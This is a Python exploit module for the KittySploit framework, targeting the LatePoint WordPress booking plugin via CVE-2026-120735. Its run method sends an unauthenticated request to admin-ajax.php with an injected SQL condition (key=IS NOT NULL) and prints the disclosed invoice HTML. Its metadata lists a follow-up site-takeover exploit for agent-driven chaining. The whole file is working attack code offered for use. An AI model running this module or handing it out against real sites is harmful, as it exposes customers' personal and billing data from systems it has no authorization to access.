#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-120735 — LatePoint unauthenticated invoice HTML disclosure."""

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "LatePoint CVE-2026-120735 invoice disclosure",
        "description": (
            "Fetches invoice HTML via invoices__view_by_key with "
            "key=IS NOT NULL (SQL condition injection)."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-120735"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-120735"],
        "tags": ["wordpress", "latepoint", "disclosure", "cve-2026-120735", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": [
                    "scanner/http/wp_latepoint_cve_2026_120735_detect",
                    "exploits/multi/http/latepoint_cve_2026_118066_takeover",
                ],
            },
        },
    }

    output_limit = OptInteger(8192, "Invoice HTML print limit", required=False, advanced=True)

    def run(self):
        path = (
            "/wp-admin/admin-ajax.php"
            "?action=latepoint_route_call"
            "&route_name=invoices__view_by_key"
            "&return_format=html"
            "&key=IS+NOT+NULL"
        )
        r = self.http_request("GET", path, allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            print_error("Invoice route did not return HTML")
            return False
        body = r.text or ""
        markers = ("os-invoice-wrapper", "data-invoice-id=")
        if not all(m in body for m in markers):
            print_error("Response is not a LatePoint invoice")
            return False
        lim = int(self.output_limit or 8192)
        print_success("LatePoint invoice HTML disclosed")
        print_status(body if lim <= 0 else body[:lim])
        self.set_info(severity="high", cve="CVE-2026-120735")
        return True